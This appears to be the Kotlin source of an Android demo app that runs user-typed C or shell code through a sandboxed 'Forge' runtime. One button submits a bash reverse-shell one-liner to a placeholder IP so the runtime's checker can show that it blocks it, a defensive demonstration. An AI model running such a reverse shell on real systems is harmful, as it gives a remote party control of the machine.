package com.example.helloforge

import android.app.Activity
import android.graphics.Typeface
import android.os.Bundle
import android.view.View
import android.widget.*
import java.io.InputStream
import kotlin.concurrent.thread

/** Type a program, press a button, see what it says while it runs. */
class Main : Activity() {
    private lateinit var out: TextView; private lateinit var code: EditText; private var now: Forge.Program? = null
    private val forge by lazy { Forge(this) }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b); val pad = (16 * resources.displayMetrics.density).toInt()
        val box = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(pad, pad * 3, pad, pad * 3) }; setContentView(ScrollView(this).apply { addView(box) })
        fun button(t: String, f: () -> Unit) = box.addView(Button(this).apply { text = t; setOnClickListener { f() } })
        code = EditText(this).apply { typeface = Typeface.MONOSPACE; setText("#include <stdio.h>\n\nint main(void) {\n    puts(\"Hello from C\");\n}\n") }; box.addView(code)
        out = TextView(this).apply { typeface = Typeface.MONOSPACE; setTextIsSelectable(true) }
        button("Run as C") { go { forge.run("c", code.text.toString()) } }
        button("A real terminal") { go { forge.exec("sh", "-c", "tty; uname -m; ls -la", terminal = true) } }
        button("Something the checker blocks") { go { forge.run("bash", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1") } }
        button("Stop") { thread { runCatching { now?.stop() } } }
        box.addView(out)
        say(if (Forge.here(this)) "This is Atlarilic OS.\n" else "This phone does not run Atlarilic OS.\n")
    }
    private fun say(t: String) = runOnUiThread { out.append(t) }

    private fun go(start: () -> Forge.Program) = thread {
        runOnUiThread { out.text = "" }
        try {
            val p = start().also { now = it }; p.input.close()
            val e = thread { pour(p.errors) }; pour(p.output); e.join()
            val end = p.end(); say("\n[${end.stage} ended with ${end.code} after ${end.millis} ms${if (end.why.isEmpty()) "" else ": " + end.why}]\n")
        } catch (e: Forge.Needs) {
            // The user has to do something. Show them the screen for it, and let them press the button again afterwards.
            say(e.message + "\n"); e.reasons.forEach { say(" - $it\n") }; startIntentSender(e.ask.intentSender, null, 0, 0, 0)
        } catch (e: Forge.Blocked) { say("Blocked:\n"); e.reasons.forEach { say(" - $it\n") } } catch (e: Exception) { say("${e.message}\n") }
    }
    private fun pour(i: InputStream) = i.bufferedReader().use { r -> val b = CharArray(4096); while (true) { val n = r.read(b); if (n < 0) break; say(String(b, 0, n)) } }
}
